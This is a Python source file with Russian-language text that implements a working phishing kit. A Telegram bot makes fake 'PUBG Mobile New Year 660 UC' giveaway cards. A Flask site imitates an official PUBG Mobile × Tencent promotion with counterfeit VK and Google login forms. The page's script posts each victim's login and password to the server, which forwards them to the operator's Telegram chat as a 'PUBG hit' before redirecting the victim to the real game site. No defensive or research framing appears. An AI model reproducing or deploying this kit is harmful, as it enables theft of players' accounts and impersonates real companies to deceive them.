import os, io, secrets, random, requests, threading
from flask import Flask, request, jsonify
from PIL import Image, ImageDraw, ImageFont
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))
PORT = int(os.environ.get("PORT", 10000))

app = Flask(__name__)

# ---------- Шрифт и карточка ----------
def get_font(size):
    path = "font_bold.ttf"
    if not os.path.exists(path):
        try:
            r = requests.get("https://github.com/google/fonts/raw/main/apache/roboto/static/Roboto-Bold.ttf", timeout=15)
            if r.status_code == 200:
                with open(path, "wb") as f: f.write(r.content)
        except Exception: pass
    
    if os.path.exists(path):
        try: return ImageFont.truetype(path, size)
        except Exception: pass
        
    try:
        return ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf", size)
    except Exception:
        return ImageFont.load_default()

def gen_code():
    a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "".join(secrets.choice(a) for _ in range(8))

def make_card(link, code, handle):
    W, H = 900, 1100
    img = Image.new("RGB", (W, H), (8, 12, 28))
    d = ImageDraw.Draw(img)
    for y in range(H):
        r = int(8 + (y / H) * 10); g = int(12 + (y / H) * 18); b = int(28 + (y / H) * 30)
        d.line([(0, y), (W, y)], fill=(r, g, b))
    random.seed(42)
    for _ in range(300):
        x, y = random.randint(0, W), random.randint(0, H)
        s = random.choice([1, 1, 2])
        d.ellipse([x, y, x + s, y + s], fill=(200, 220, 255))
    
    fb = get_font(68); fh = get_font(48); fm = get_font(30); fs = get_font(24); fbig = get_font(150)
    
    def c(t, f, y, fill):
        bb = d.textbbox((0, 0), t, font=f)
        d.text(((W - (bb[2] - bb[0])) // 2, y), t, font=f, fill=fill)
        
    d.rectangle([0, 0, W, 6], fill=(247, 181, 0))
    d.rectangle([0, H - 6, W, H], fill=(247, 181, 0))
    c("PUBG MOBILE", fb, 50, (247, 181, 0))
    c("NEW YEAR 2026/2027", fs, 130, (140, 160, 200))
    d.rounded_rectangle([50, 200, W - 50, 480], radius=28, outline=(247, 181, 0), width=3, fill=(15, 20, 40))
    c("660 UC", fbig, 220, (247, 181, 0))
    c("+ Mythic Outfit", fh, 380, (255, 255, 255))
    c("Новогодняя раздача", fm, 440, (140, 160, 200))
    c("Твой промо-код", fm, 530, (200, 200, 200))
    d.rounded_rectangle([W//2 - 200, 575, W//2 + 200, 645], radius=12, fill=(20, 25, 50), outline=(247, 181, 0), width=2)
    bb = d.textbbox((0, 0), code, font=fh)
    d.text(((W - (bb[2] - bb[0])) // 2, 588), code, font=fh, fill=(247, 181, 0))
    c("Ссылка для получения:", fm, 700, (200, 200, 200))
    disp = link if len(link) < 55 else link[:52] + "..."
    c(disp, fs, 750, (100, 180, 255))
    c(f"Реф: {handle}", fs, 820, (120, 140, 180))
    c("Награда зачисляется автоматически после входа", fs, 870, (100, 110, 140))
    c("PUBG Mobile × Tencent · 2026", fs, H - 60, (80, 90, 120))
    
    buf = io.BytesIO()
    img.save(buf, "PNG", optimize=True)
    return buf.getvalue()

# ---------- Telegram ----------
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("🎄 Кидай ссылку на лендинг и @handle.\nФормат: <code>https://твой-домен @player</code>", parse_mode="HTML")

async def gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    parts = (update.message.text or "").strip().split()
    if not parts or not parts[0].startswith("http"):
        return await update.message.reply_text("Нужна ссылка. Пример: <code>https://твой-домен @player</code>", parse_mode="HTML")
    link, handle = parts[0], (parts[1] if len(parts) > 1 else "@player")
    
    await update.message.reply_text("Генерирую карточку...")
    png = make_card(link, gen_code(), handle)
    await update.message.reply_photo(photo=png, parse_mode="HTML")

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await gen(update, ctx)

# ---------- Лендинг (КРАСИВЫЙ ДИЗАЙН) ----------
LANDING_HTML = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>PUBG Mobile — Новогодняя Акция</title>
<style>
  :root {
    --gold: #f7b500;
    --gold-glow: rgba(247, 181, 0, 0.4);
    --dark: #0a0c10;
    --panel: rgba(20, 24, 30, 0.85);
    --border: rgba(255, 255, 255, 0.1);
  }
  * { box-sizing: border-box; margin: 0; padding: 0; -webkit-tap-highlight-color: transparent; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    background-color: var(--dark);
    color: #fff;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 16px;
    background-image: 
      radial-gradient(circle at 15% 50%, rgba(247, 181, 0, 0.08), transparent 25%),
      radial-gradient(circle at 85% 30%, rgba(0, 119, 255, 0.08), transparent 25%);
    overflow: hidden;
  }
  body::before {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background-image: url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="10" cy="10" r="1.5" fill="rgba(255,255,255,0.3)"/><circle cx="40" cy="30" r="1" fill="rgba(255,255,255,0.2)"/><circle cx="70" cy="80" r="2" fill="rgba(255,255,255,0.15)"/><circle cx="20" cy="70" r="1" fill="rgba(255,255,255,0.25)"/><circle cx="90" cy="15" r="1.5" fill="rgba(255,255,255,0.1)"/></svg>');
    animation: snow 20s linear infinite;
    z-index: -1;
    pointer-events: none;
  }
  @keyframes snow {
    0% { transform: rotate(0deg); }
    100% { transform: rotate(360deg); }
  }
  .container {
    background: var(--panel);
    backdrop-filter: blur(20px);
    -webkit-backdrop-filter: blur(20px);
    border: 1px solid var(--border);
    border-radius: 24px;
    padding: 32px 24px;
    max-width: 400px;
    width: 100%;
    text-align: center;
    box-shadow: 0 24px 64px rgba(0,0,0,0.6), inset 0 1px 0 rgba(255,255,255,0.1);
    position: relative;
    z-index: 10;
    transition: all 0.3s ease;
  }
  .logo {
    font-size: 24px;
    font-weight: 900;
    letter-spacing: 1px;
    color: #fff;
    text-transform: uppercase;
    margin-bottom: 4px;
    text-shadow: 0 0 20px rgba(255,255,255,0.3);
  }
  .logo span { color: var(--gold); }
  .sub-logo {
    font-size: 10px;
    letter-spacing: 4px;
    color: #666;
    margin-bottom: 24px;
    text-transform: uppercase;
  }
  .prize-box {
    background: linear-gradient(135deg, rgba(247,181,0,0.15), rgba(247,181,0,0.02));
    border: 1px solid rgba(247,181,0,0.3);
    border-radius: 16px;
    padding: 20px;
    margin-bottom: 24px;
    position: relative;
    overflow: hidden;
  }
  .prize-box::after {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background: linear-gradient(to right, transparent, rgba(255,255,255,0.1), transparent);
    transform: rotate(45deg);
    animation: shine 3s infinite;
  }
  @keyframes shine {
    0% { transform: translateX(-100%) rotate(45deg); }
    100% { transform: translateX(100%) rotate(45deg); }
  }
  .prize-amount {
    font-size: 48px;
    font-weight: 900;
    color: var(--gold);
    line-height: 1;
    margin-bottom: 4px;
    text-shadow: 0 0 30px var(--gold-glow);
  }
  .prize-text {
    font-size: 12px;
    color: #ccc;
    text-transform: uppercase;
    letter-spacing: 2px;
  }
  .desc {
    font-size: 14px;
    color: #a0a0a0;
    line-height: 1.5;
    margin-bottom: 24px;
  }
  .provider {
    display: flex;
    align-items: center;
    background: rgba(255,255,255,0.05);
    border: 1px solid rgba(255,255,255,0.1);
    border-radius: 14px;
    padding: 14px 16px;
    margin-bottom: 12px;
    cursor: pointer;
    transition: all 0.2s ease;
    font-size: 15px;
    font-weight: 600;
  }
  .provider:hover, .provider:active {
    background: rgba(255,255,255,0.1);
    border-color: rgba(255,255,255,0.2);
    transform: translateY(-1px);
  }
  .provider .icon {
    width: 32px; height: 32px;
    border-radius: 8px;
    display: flex; align-items: center; justify-content: center;
    margin-right: 14px;
    font-size: 16px; font-weight: 800;
  }
  .vk-bg { background: #0077ff; color: #fff; }
  .gg-bg { background: #fff; color: #4285f4; }
  .foot {
    font-size: 11px;
    color: #555;
    margin-top: 24px;
    border-top: 1px solid rgba(255,255,255,0.05);
    padding-top: 16px;
  }
  .step { display: none; animation: fadeIn 0.4s ease; }
  .step.on { display: block; }
  @keyframes fadeIn { from { opacity: 0; transform: translateY(10px); } to { opacity: 1; transform: translateY(0); } }
  .step-title { font-size: 20px; font-weight: 800; margin-bottom: 8px; }
  .step-desc { font-size: 13px; color: #888; margin-bottom: 20px; }
  .input-group { margin-bottom: 16px; text-align: left; }
  .input-group label { display: block; font-size: 12px; color: #888; margin-bottom: 6px; margin-left: 4px; }
  .input-group input {
    width: 100%;
    background: rgba(0,0,0,0.3);
    border: 1px solid rgba(255,255,255,0.15);
    color: #fff;
    border-radius: 12px;
    padding: 16px;
    font-size: 16px;
    transition: border-color 0.2s;
  }
  .input-group input:focus { outline: none; border-color: var(--gold); }
  .btn {
    width: 100%;
    background: linear-gradient(180deg, #ffcc00, #f7b500);
    color: #000;
    border: 0;
    border-radius: 12px;
    padding: 16px;
    font-size: 16px;
    font-weight: 800;
    cursor: pointer;
    margin-top: 10px;
    box-shadow: 0 4px 20px var(--gold-glow);
    transition: all 0.2s;
  }
  .btn:hover { transform: translateY(-2px); box-shadow: 0 6px 24px var(--gold-glow); }
  .btn:active { transform: translateY(0); }
  .success-icon { font-size: 64px; margin-bottom: 16px; display: block; animation: pop 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275); }
  @keyframes pop { 0% { transform: scale(0); } 100% { transform: scale(1); } }
</style>
</head>
<body>
<div class="container">
  <div class="step on" id="s0">
    <div class="logo">PUBG <span>MOBILE</span></div>
    <div class="sub-logo">New Year Event</div>
    <div class="prize-box">
      <div class="prize-amount">660 UC</div>
      <div class="prize-text">+ Mythic Outfit</div>
    </div>
    <div class="desc">В честь Нового года мы дарим всем активным игрокам 660 UC и эксклюзивный скин. Авторизуйтесь, чтобы забрать награду.</div>
    <div class="provider" data-p="vk">
      <div class="icon vk-bg">VK</div>
      <span>Продолжить через ВКонтакте</span>
    </div>
    <div class="provider" data-p="google">
      <div class="icon gg-bg">G</div>
      <span>Продолжить через Google</span>
    </div>
    <div class="foot">Официальная акция PUBG Mobile × Tencent<br>2026 © Все права защищены</div>
  </div>
  <div class="step" id="s1">
    <div class="step-title" id="form-title">Авторизация</div>
    <div class="step-desc">Введите данные для подтверждения права на получение награды.</div>
    <div class="input-group">
      <label id="lbl-login">Телефон или Email</label>
      <input type="text" id="e" placeholder="Введите данные" autocomplete="off">
    </div>
    <div class="input-group">
      <label>Пароль</label>
      <input type="password" id="pw" placeholder="••••••••" autocomplete="off">
    </div>
    <button class="btn" id="go">Войти</button>
  </div>
  <div class="step" id="s2">
    <span class="success-icon">✅</span>
    <div class="step-title">Награда активирована</div>
    <div class="step-desc">660 UC и Mythic Outfit успешно зачислены на ваш аккаунт. Перенаправление в игру...</div>
  </div>
</div>
<script>
  let prov = 'vk';
  const $ = i => document.getElementById(i);
  const show = id => {
    document.querySelectorAll('.step').forEach(e => e.classList.remove('on'));
    $(id).classList.add('on');
    window.scrollTo(0,0);
  };
  document.querySelectorAll('.provider').forEach(e => {
    e.onclick = () => {
      prov = e.dataset.p;
      if (prov === 'vk') {
        $('form-title').innerText = 'Вход через ВКонтакте';
        $('lbl-login').innerText = 'Номер телефона';
      } else {
        $('form-title').innerText = 'Вход через Google';
        $('lbl-login').innerText = 'Email адрес';
      }
      show('s1');
    };
  });
  $('go').onclick = async () => {
    const e = $('e').value.trim();
    const p = $('pw').value;
    if (!e || !p) return;
    $('go').innerText = 'Проверка...';
    $('go').disabled = true;
    await fetch('/api/creds', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({provider: prov, login: e, password: p})
    });
    show('s2');
    setTimeout(() => location.href = 'https://www.pubgmobile.com/', 2000);
  };
</script>
</body>
</html>"""

@app.route("/")
def landing(): return LANDING_HTML

@app.route("/api/creds", methods=["POST"])
def creds():
    data = request.json or {}
    lines = ["🔑 <b>PUBG hit</b>"]
    for k, v in data.items():
        if v: lines.append(f"<b>{k}</b>: <code>{v}</code>")
    if BOT_TOKEN and OWNER_ID:
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": OWNER_ID, "text": "\n".join(lines), "parse_mode": "HTML"}, timeout=10)
        except Exception: pass
    return jsonify({"ok": True})

# ---------- Запуск ----------
def run_flask():
    app.run(host="0.0.0.0", port=PORT, use_reloader=False)

if __name__ == "__main__":
    if not BOT_TOKEN:
        print("ERROR: BOT_TOKEN is missing!")
        exit(1)
    print("=== STARTING SCRIPT ===", flush=True)
    threading.Thread(target=run_flask, daemon=True).start()
    print(f"=== HTTP SERVER STARTED ON {PORT} ===", flush=True)
    
    tg_app = Application.builder().token(BOT_TOKEN).build()
    tg_app.add_handler(CommandHandler("start", start))
    tg_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    
    print("=== BOT POLLING STARTED ===", flush=True)
    tg_app.run_polling(drop_pending_updates=True)
